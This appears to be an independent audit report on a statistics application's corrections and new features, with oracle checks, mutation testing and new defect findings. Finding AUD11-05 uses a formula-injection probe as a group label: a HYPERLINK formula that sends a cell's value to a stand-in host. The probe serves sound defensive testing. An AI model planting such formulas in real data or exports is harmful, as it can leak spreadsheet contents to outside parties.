# ALPHA3-AUD11: corrective re-audit of AUD9-01..09 and first audit of the gap work (17a3148)

Target: `a3/ui` @ `17a3148c9f99727dbca49029a2d238a279c0faf7` (pinned read-only at `E:\sx_a3_aud11b`), predecessor
`a7eb040` (ALPHA3-AUD9). Diff `a7eb040..17a3148`: 19 files, +2085 / −101. The commits are abdb72c (B-03 mixed vs GEE),
01697d0 (B-07 ANOVA / trajectory / GEE plots), e900ccf (B-05 key facts), 6d7e184 (AUD9 corrections) and 17a3148 (report).
Scope:
- (a) the corrections for AUD9-01..09 and the AUD9 surviving mutants;
- (b) the new gap work;
- the hooks in `analysis/framework.py`, `analysis/mixed.py` and `export/exporters.py`.

Auditor: independent. I did not write or change any code under review.

Probes, outputs and runners are in `E:\sx_a3_work\audit11\`:
- AUD9 probes re-pointed at the pin: `test_aud9_probes.py` → `probes_aud9_rerun.out`;
- new probes: `test_aud11_mixed.py`, `_plots.py`, `_facts.py`, `_multinom.py`, `_inject.py`, `_misc.py` and `_gui.py`, with
  their `*_probes.out` / `*_run.out`;
- the a7eb040 comparison render `old_report.py` → `old_report.out`;
- the red run `red_on_a7eb040.out`;
- the mutant runner `mutants11.py` → `mutants11.out` / `mutants_run.log`;
- the regression run `regression.out` / `regression.xml`;
- runners `pt.bat`, `pta.bat`, `py.bat`, `py_old.bat`, `red.bat` and `mut.bat`.

Scratch is in `E:\sx_tmp\aud11\`, including the fresh-Rscript folders `fresh_glmer\` and `fresh_mixed\`.

Oracles: statsmodels (MixedLM ML/REML, GEE exchangeable / independence, MNLogit, OLS), SciPy, my own GLS covariance, and
an independent `Rscript --vanilla` lme4 script in a separate folder. The application's own output was never used as an
oracle. `E:\sx_a3_aud11` was not touched.

## 1. Closure table (AUD9)

| Item | Verdict | Evidence |
|---|---|---|
| AUD9-01 (P1) interpretation null / scale | **CLOSED for the reported cases; the correction introduced AUD11-01 (P1)** | AUD9 probes re-run on the pin (`probes_aud9_rerun.out`): **21 / 21 pass**. Poisson: "[1.426, 1.798] on the ratio scale … excludes 1; positive", which matches statsmodels exp(CI). The prop_two RR and the 2×2 OR now include 1. Comparison rows keep their approach label and are judged against 0. The intercept is not judged. Red on a7eb040 is confirmed (`red_on_a7eb040.out`: 16 of the 18 AUD9 tests fail; the 2 passing are the M11 / M18 killers). **However, the new `scaled()` judges multinomial coefficients against 0 using their RRR-scale interval (AUD11-01).** |
| AUD9-02 (P2) groups / orientation | **CLOSED (P3 residual AUD11-06)** | `p4`: a reversed MW source stays b vs a. `p5`: with a treatment-reversed source, the t-tests (b minus a) and MW (b vs a) agree. `p19`: on 2 of 3 levels, all 4 fits are OK with n = 60, and nothing fails in R. Mismatched orientations raise a Check (N13 killed). Residual: the orientation parser gives a false "oriented differently" Check for decimal labels (AUD11-06). |
| AUD9-03 (P2) one-sided interval | **CLOSED** | `p3`: Results show "95% CI [5.246, ∞]". Limitations no longer contain "not available". N14 killed. |
| AUD9-04 (P2) plot verifier | **PARTIAL → AUD11-04 (P2)** | For the AUD9 kinds, tampering is now detected (`p7`, `PL6`): a +5 t-test group mean, n, a foreign binding, a copied result, a shifted lm / Poisson line, sign-flipped fitted values, and renamed or swapped coefficient keys. One-way ANOVA cell mean / lo / hi / label tampering is detected (`PL1`). The window lists only the checks performed. **The new B-07 kinds are largely unverified, and Welch ANOVA is labelled as checked when it is not** (AUD11-04). |
| AUD9-05 (P3) comparison code / export | **CLOSED** | `misc_r2.out`: the multi-result export (xlsx, docx, R) of a project with a mixed-vs-GEE comparison writes a runnable bundle per fit. The comparison gets REPRODUCTION_UNAVAILABLE.txt with the true reason ("a comparison runs no R code of its own …"). There is no "1.3.5" text and no `recorded_code_not_runnable.R`. The project saves and reopens (6 results). |
| AUD9-06 (P3) criteria order / sensitivity / M02 | **CLOSED** | M02 is killed (`test_aud9_06`). Developer test for roster order and sensitivity list passes. M16: see §3; the developer's equivalence claim is **correct**. |
| AUD9-07 (P3) plot-window defects | **CLOSED** | `p12`: the estimate-panel CSV is one row: estimate, lo, hi, null. (b)–(e) are covered by `test_aud9_07_*` (passes). The code is read: clipping at `plot_view.py:86,101,146`, `has_offset` at `plots.py:151,263`, the logistic OR forest at `plots.py:377-381`. M11 killed. |
| AUD9-08 (P3) Copy precision | **CLOSED; formula injection split out as AUD11-05** | `p18` passes: "3" stays "3" and 2**60+1 is exact. M14 killed. |
| AUD9-09 (P3) visualization replay | **CLOSED** | `test_aud9_09` passes (fresh Rscript). `eda.py:235-236,310-311` enable the bundle for the Visualization view. |
| AUD9 ATA coverage gap | **CLOSED (integrator evidence)** | `E:\sx_a3_work\logs\cand_17a3148.txt` (11:14 today): ATA-001..008 CONTRACT_PASS / GUI_PASS and ATA-R01 REFUSAL_PASS on 17a3148. I read this log; I did not run it myself. |

**Counts (10 items):**
- CLOSED: 7 (-02, -03, -05, -06, -07, -08, -09);
- CLOSED-with-regression: 1 (-01, which caused AUD11-01);
- PARTIAL: 1 (-04);
- coverage gap closed: 1 (ATA).

### Gap work (first audit)

| Item | Verdict | Evidence |
|---|---|---|
| B-03 REML never compared by likelihood; ML refits explicit | **PASS (Satterthwaite / ML sources); FAIL for Kenward-Roger sources (AUD11-02)** | Checked against statsmodels (`M1`, `M4`); details below this table. |
| B-03 conditional vs marginal caution; nothing chosen | **PASS** | The CAUTION text is the notes of "Fixed effects side by side" and is in `values.notes`. There are no "best / preferred / winner / recommended" fields or text, except the library's NO_SMALLEST_P sentence. The GUI shows the caution as the button tooltip and in the output (`gui_probes.out`). Mutant N04 (caution removed) **survives**: no test pins the table note. |
| B-03 identical-row verification | **PASS for the fits; FAIL for source vs fits (AUD11-03)** | A tampered fit identity gives "Check: the fits used different rows; no criterion is compared" and no deltas (`M5a`). N03 (check forced true) **survives**: no test uses differing rows. Row identity is position-only (AUD11-03). |
| B-03 GUI | **PASS (except AUD11-02)** | With a real AppState and real R (`gui_probes.out`): 4 fits and 1 comparison are added, and the original is unchanged. The comparison becomes current, and the button then states "not a single fitted model". |
| B-07 coordinates / bands vs independent oracles | **PASS** | All four checks agree with their oracles; details below this table. |
| B-07 no R on styling | **PASS** | An instrumented worker shows **0** R calls when opening, toggling intervals and grabbing the GEE trajectory and one-way interaction windows (`PL5`). |
| B-07 verifier | **FAIL: AUD11-04 (P2)** | See §2. |
| B-05 key facts vs tables | **PASS for invented facts; FAIL via AUD11-01; P3 AUD11-09** | Battery of 18 results (`facts_probes.out`). Every number in a key-fact line is a stored cell, a row count or n (my parser's only misses were "24," comma tokens). Removing a table removes its lines; the only change is that the next test becomes "First test". **Missing:** the 7th effect of a 3-factor ANOVA (a:b:c) is silently dropped (6-row cap). The multinomial key fact pairs B with the RRR interval (AUD11-01). |
| Hooks: framework.py / mixed.py / exporters | **PASS** | Details below this table. |

B-03 likelihood evidence (`M1`, `M4`):
- **Gaussian REML source:**
  - the REML refit's fixed effects equal statsmodels REML (t 0.374471 vs 0.374471);
  - the explicit ML refit has logLik −317.2861, the same as statsmodels ML to 1e-6;
  - AIC equals −2llf + 2·6;
  - the REML row carries logLik / AIC / BIC but delta_AIC None, with the REML reason;
  - no delta is computed when only one ML likelihood exists.
- **GEE (exchangeable):** coefficients agree with statsmodels to 1e-5 and the robust SE to 1e-3.
- **GEE source:** the random-intercept ML fit has llf −333.841635364, the same as statsmodels to 1e-12. QIC deltas only among the three working correlations.

B-07 oracle evidence:
- **One-way ANOVA (unbalanced, 90%):** cell means and pooled intervals equal statsmodels OLS ± t(df_resid)·√(MSE/n) to 1e-9 (`PL1`).
- **lme4, categorical time, factor series, numeric covariate held at its mean:** within 4.0e-6 of statsmodels REML with my own GLS (X'V⁻¹X)⁻¹ band (`PL3`).
- **glmer trajectory and band:** 5e-16 from an independent fresh Rscript lme4 computation (`PL4`).
- **Binary GEE exchangeable marginal band:** 1.2e-5 from statsmodels `cov_robust` (`PL4`).

Hooks evidence:
- framework renames GLM coefficient names (spaces and factor levels) consistently, and verify gives [] (`PL6`).
- The mixed exact script with the appended payload replays in a fresh Rscript folder: "Model identity reproduced … Results reproduced" (`R1`).
- The export with a comparison works (`misc_r2.out`).
- Regression: **696 passed, 6 skipped, 0 failed** (563 s; `regression.out`, `regression.xml`). This is the developer's 32-file set plus all `test_alpha3_*` / `test_w1_*`.

## 2. New findings

### AUD11-01 (P1, CONFIRMED, regression introduced by the AUD9-01 correction): multinomial coefficients are judged against 0 using their relative-risk-ratio interval, so every coefficient "excludes the null value 0; positive"
**Where.**
- `analysis/reporting.py:337-343` (`scaled`): with `f.ratio = RRR` but no `rrr_ci_*` columns, the row falls through to the `B` branch, which uses `f.ci`.
- `builders.py:791` (C42 `multinom_reg`) and `mixed.py:1076` (mixed `mblogit`) store `ci_low = exp(B − z·SE)` and `ci_high = exp(B + z·SE)`. These are **RRR-scale** values in the generic CI columns.
- Because exp(·) > 0, every multinomial interval "excludes 0" and is "positive".

**Reproduction** (`test_aud11_multinom.py`, `multinom_probes.out`; n = 300, category B has no association with x).
- The oracle (statsmodels MNLogit) gives B = −0.1629 with log-CI [−0.454, 0.128], so the interval **includes 0**.
- The pin reports: *"x: the 95% interval [0.635, 1.137] on the log scale (coefficient) excludes the null value 0; the direction of the estimate is positive (above 0)."* The interval is the RRR interval, it is not on the log scale, it actually includes 1, and the true direction is negative.
- Results (all 4 styles) and Key facts attach the RRR interval to B: "B = −0.163 (95% CI [0.635, 1.137])". The two rows "x" also do not name their comparison category.
- **On a7eb040** the same stored result renders "x: the 95% interval [0.635, 1.137] includes the null value 1" (`old_report.out`), which is correct. The bug is new.

**Impact.** False statistical conclusions (wrong "excludes", wrong direction) for every multinomial regression and every multinomial mixed model, at every level and style. This is the AUD9-01 failure class, so it is P1.

**Fix.** Rename the multinomial columns to `rrr_ci_low` / `rrr_ci_high`, which are already in `RATIO_LOW_COLS`. Alternatively, make `scaled()` refuse to use `ci_*` when a ratio column exists without a ratio interval (fail closed). Add the comparison category to the label. Add a C42 test with a CI that includes 1, checked against MNLogit (the reproduction above), and an mblogit test.

### AUD11-02 (P2, CONFIRMED): mixed vs GEE cannot run for a Kenward-Roger source; the button is enabled and the run aborts with a misleading message
**Where.**
- `analysis/compare_mixed.py:69-73`: the explicit ML refit copies the source spec and keeps `inference="kenward_roger"`.
- `mixed.build` → `validate` raises at `mixed.py:278-279`: "Kenward-Roger df are defined for REML fits: set estimation to REML."
- `compare_mixed.refusal()` does not know this, so `MixedPage._sync_approaches` enables the button.
- `cm.run` lets the exception escape, so the whole comparison is lost.

**Reproduction.**
- `M2` (`mixed_run.out`): the plan validates as REML ✓, ML ✗ (the message above), GEE ✓, GEE ✓. `cm.run` raises `MixedInputError`.
- GUI with real R (`gui_probes.out`, `G1[kenward_roger]`): the button is enabled, no result is added, and the output says "set estimation to REML" for a model that is already REML.

KR is a registered inference option for Gaussian lme4 REML fits. B-03 says the registered comparison applies to it, and refusals must happen before R with their reason.

**Fix.** Set `inference="satterthwaite"` (or "lrt") on the ML refit and on the GEE specs. Validate every planned spec in `approaches()`, so that an impossible plan is refused with a reason before R. Add a KR test.

### AUD11-03 (P2, CONFIRMED): source vs approaches identity is checked on row positions only; a different model or different data is reported as the same rows and labelled "as fitted"
**Where.** `analysis/compare_mixed.py:101-104` (`_rows` reads only `identity.rows`, a hash of the row names) and `:130`, `:138-147`. The fits carry `identity.design` and `identity.response` hashes that are never compared.

**Reproduction.**
- `M6`: fit `y ~ t + d` with d continuous (terms `d`). Then set d's project measurement to nominal and run the comparison:
  - status OK, with no Check;
  - Sample overlap: "original result: same_rows_as_fits True";
  - "Mixed model (REML, as fitted)" has terms `d=1`, `d=2`, which is a different model;
  - the design hashes are 5c43efdc… for the source and e847d1c7… for the refit.
- `M5b`: replace the data with one outcome value +50. Again same_rows True and status OK, with fixed effects 1.057 / 0.148 against the source's 0.596 / 0.386.

**Impact.** The comparison asserts verified identity ("equal values = exactly the same observations", "as fitted") for fits that are not the source model or data. This is "same N, different content". B-03 requires the comparison of fit identity.

**Fix.** Compare `rows`, `response` and `design` (and the spec) of the source with the "as fitted" refit. On any difference, raise a Check, say "refitted on the current data / coding" instead of "as fitted", and set `same_rows_as_fits` from the full identity. Add a test that changes the measurement level. (The builder Compare approaches has the same position-only `row_positions_sha256` convention; review it under the same rule.)

### AUD11-04 (P2, CONFIRMED): the plot verifier does not cover most of the new B-07 plots, and for Welch ANOVA it reports a check that does not check the drawn values
**Where.** `analysis/plots.py:448-489` (`verify_report`). The tamper matrix is in `plots_probes.out`.

| Plot | Tampered field | Detected? |
|---|---|---|
| Factorial ANOVA | cell mean +5 | **no** |
| Factorial ANOVA | lo −5 | **no** |
| Factorial ANOVA | raw_n permuted (same sum) | **no** |
| Welch ANOVA | plotted `mean` +5 | **no** |
| Welch ANOVA | lo / hi ±5 | **no** |
| lme4 trajectory | `traj.x` +1 | **no** |
| lme4 trajectory | series labels swapped (ctl ↔ trt) | **no** |
| lme4 observed-vs-fitted | `fitted_subject` +3 | **no** |
| lme4 observed-vs-fitted | `observed` +3 | **no** |
| glmer trajectory | fit / hi +0.2 | **no** (only binding and n are checked) |
| GEE trajectory | fit / lo ±0.2 | **no** (only binding and n are checked) |
| lm / Gamma model band | lo −1 | **no** (not claimed) |

For each plot:
- **Factorial ANOVA.** The only checks are "cell sizes" (the sum of raw_n), although "Estimated marginal means: all cells" is in the result.
- **Welch ANOVA.** The window says *"Checked against this result: …; group means and sizes; cell sizes"*. That check compares `raw_mean`, while the panel draws `mean`, `lo` and `hi`, none of which is checked.
- **glmer and GEE trajectories.** Only the binding and n are checked, although glmer has a "Predicted probabilities" table and GEE has the robust covariance.

What works: one-way ANOVA (vs its EMM table) and the Gaussian lme4/nlme trajectory fit / lo / hi.

The developer report says "cell means and intervals vs the emmeans table" and "the trajectory … is verified against it value by value". The first holds only for one-factor ANOVA. The second holds only for Gaussian lme4/nlme fit / lo / hi. B-07 requires "coordinate / interval verification independently of renderer". Mutants N17, N21 and N15 (binding rows ignored) **survive**: no developer test tampers ANOVA cells or the row binding.

**Fix.**
- Verify the factorial cells against "Estimated marginal means: all cells".
- Verify Welch `mean / lo / hi` against "Group descriptives" plus a recomputed t interval (or state "not checked").
- Verify glmer against "Predicted probabilities" (the 8 grid rows) and GEE by recomputing from the coefficient table.
- Check the trajectory x and series against the table's time and group columns.
- Check observed-vs-fitted against the observed data / residuals.
- Add tamper tests for each.

### AUD11-05 (P2 for xlsx; P3 for CSV / clipboard; CONFIRMED): a leading "=" in a stored label is exported to Excel as a live formula
**Where.** `export/exporters.py:549` (`write_xlsx` → `pandas.to_excel(engine="openpyxl")`). `gui/widgets/result_actions.py:100` (`table_csv`) and Copy write the text raw.

**Reproduction** (`inject_probes.out`). A dataset whose group levels are `=1+1` and `=HYPERLINK("http://example.invalid/?leak="&B2,"open")` is imported, and a Welch t-test is run.
- The labels are stored verbatim (correct).
- The multi-result `statexplore_results.xlsx` has cells A2 / A3 of the "Group descriptives" sheet with **`data_type='f'`**. These are live formulas, so Excel shows `2` instead of the label, and the HYPERLINK reads another cell.
- The table CSV writes `=1+1,…`, which Excel evaluates on open.

**Assessment.**
- **xlsx is a real defect.** The app itself turns stored text into a formula, so the exported workbook no longer matches the result (integrity). Crafted data from a third party can make the export call out (HYPERLINK on click; WEBSERVICE on recalculation where Excel allows it).
- **The xlsx fix changes no stored text:** write the cells as strings (openpyxl `cell.data_type = "s"` / `quotePrefix`, or post-process the workbook). The owner design question cited by the developer applies only to CSV / TSV.
- **CSV / TSV and clipboard:** the CSV is faithful text, and evaluation is the spreadsheet's interpretation. Recommend an opt-in or default OWASP-style neutralisation (prefix `'` for cells starting with `= + - @ \t \r`) with a note, as defence in depth: P3.

### AUD11-06 (P3, CONFIRMED): the Compare approaches orientation parser truncates decimal labels and raises a false "oriented differently" Check
**Where.** `analysis/compare_approaches.py:107`: `^[^:]+: (.+?) vs (.+?)\.` stops at the first "." in the label.

**Reproduction** (`misc_probes.out`, `R3`).
- A Welch t-test on `dose` with levels 0.5 / 1.5.
- MW orientation is parsed as "0.5 vs 1"; the t-tests as "0.5 minus 1.5".
- The comparison gets status WARNING with *"Check: the approaches are oriented differently … Mann-Whitney U: 0.5 vs 1"*, although all fits are oriented 0.5 vs 1.5.
- Labels containing ":" have the same problem.

**Fix.** Take the orientation from structured fields (the fit's `group1` / `group2` options, or the group table order), not from note text. Add a test with decimal and colon labels.

### AUD11-07 (P3): mixed vs GEE presentation details
- **Binary sources: mixed rows have no interval.** In "Fixed effects side by side" the glmer table has only `or_ci_*`, and `compare_mixed.py:150-160` reads only `f.ci`. Also, no row states that the estimates are log-odds (`M3`).
- **The statistic loses its name in the Results text.** It reads "test statistic statistic = 2.859" for a Wald χ², because `table_facts` uses the column name, not `statistic_name`.
- **The comparison's key facts pick an intercept.** "First test (… Mixed model (REML, as fitted): (Intercept))" appears because `reporting.py:527` matches only a bare "(Intercept)", not "approach: (Intercept)".
- **REML values sit in the AIC column.** The REML row prints its logLik / AIC / BIC in the same columns as the ML row (no delta; the reason is stated). This invites an eyeball comparison. Consider a separate "REML criterion (not comparable)" column or blanking it.
- **Diagnostics are not compared.** Convergence / singularity status is not carried into the roster (B-03 "diagnostics").

### AUD11-08 (P3, CONFIRMED): B-07 trajectory labels
- **Internal alias in the label** (`plots.py:320`). `_names()` reads `result.inputs["variables"]`, which mixed results do not have. The panel scale therefore reads "other predictors held at **v004** = 1.91903902439024": an internal alias, printed to 15 digits (`PL3`). B-07 requires explicit grid / conditioning.
- **Contradictory title** (`plots.py:325`). The Gaussian mixed panel title says "random effects = 0: conditional, not marginal". The same result's table note says "Fixed-effects (marginal, population-average) predictions" (`mixed.py:1302`), and this note is now surfaced as a key fact. With an identity link the two coincide (as the B-03 CAUTION itself says). Say "not marginal" only for the logit model.
- **Payload code in the Educational view.** The Educational view of a mixed result now contains the plot-payload code (`sx_pd_…`, `R1`). Strip the payload block, as the exact view's purpose differs.

### AUD11-09 (P3): key-facts and scale-rule details
- **Effect sizes are capped at 6 rows.** `reporting.py:538` (`t.rows[:6]`) silently drops the 7th effect of a 3-factor ANOVA (`a:b:c`), and no "further rows" note is given. Mutant N19 (cap 2) **survives**.
- **Log-scale measures are judged against 1.** `RATIO_MEASURE` (`reporting.py:312`) matches "Log odds ratio", "log risk ratio" and "Difference in log odds", so they are judged against 1 with log-scale intervals (`K3`: "[−0.1, 0.9] … excludes 1; negative"). No shipped table uses such a name today, so this is latent. It contradicts the "unknown measure is never judged" rule.
- **The superiority null is untested.** N11 (0.5 → 0) **survives**.

## 3. Mutants (`mutants11.py`, `mutants11.out`; the 9 affected test files, baseline 83 passed)

**Original AUD9 set (22):**
- KILLED 18: M01, M02, M04–M12, M14, M15, M17–M21.
- SURVIVED 4:
  - M03 and M13 are equivalent, as in AUD9;
  - M16 is equivalent (see below);
  - M22 is the no-op control.

**M16 (the developer's claim that it cannot be killed): AGREED, and for a simpler reason.** In "original" mode `view` *is* `tview` (`compare_approaches.py:172-176`). The mutant's `_flow_rows(view, names)` is therefore the identical call that produced `own`, and it returns the same rows by construction, whatever the registry. The developer's argument (identical role variables, so the common sample equals each complete-case sample) explains why the two *modes* coincide. It is not needed for the mutant's equivalence.

**New AUD11 set (21):**
- KILLED 14: N01 (REML as ML), N02 (no ML refit), N05, N06, N07 (band from 0.8·V), N08 (logit-scale binary trajectory), N09, N10, N12, N13, N14, N16 (Welch z), N18, N20.
- SURVIVED 7, all real test gaps:
  - N03 identical-rows check forced true;
  - N04 caution removed from the table;
  - N11 superiority null;
  - N15 binding rows ignored;
  - N17 cell EMM check off;
  - N19 effect-row cap;
  - N21 one-factor group check off.

## 4. Verdict

| Package | Verdict |
|---|---|
| B-05 | **NO-GO** until AUD11-01 (P1, a regression of the AUD9-01 fix) is fixed. |
| B-03 | **GO-with-fixes** after AUD11-02 and AUD11-03 (P2). Except for those, the REML / ML / GEE rules and the caution are correct against statsmodels. |
| B-07 | **GO-with-fixes** after AUD11-04 (P2). The coordinates and bands themselves are correct against four independent oracles. |
| Exports | AUD11-05: P2 for xlsx; P3 for CSV / clipboard. |
| B-09 / B-06 | GO. The AUD9 P3s are closed. |
| Hooks | No regression: 696 passed, 6 skipped; the mixed exact script replays fresh; the ATA candidate on 17a3148 passes (integrator log). |

**Overall: NO-GO.**
- **AUD11-01** makes every multinomial interpretation state a false "excludes 0, positive" conclusion. It was introduced by the AUD9-01 correction: a7eb040 rendered the same result correctly.
- **P2s:** AUD11-02, -03, -04 and -05 (xlsx) are open.

After these are fixed, with tests shown red on 17a3148 and the surviving mutants N03 / N04 / N15 / N17 / N21 killed, I expect GO-with-fixes (P3s AUD11-05 CSV, -06 … -09).

Limitations of this audit:
- The full 69-file suite was not run; I ran the 696-test regression set.
- The mblogit (mixed multinomial) case of AUD11-01 is by code proof (`mixed.py:1076`, the same columns as C42), not executed.
- The ATA result is the integrator's log, not my run.
- No frozen / installed build was exercised.

This audit is a recommendation, not gate acceptance, and is not a guarantee of zero defects.
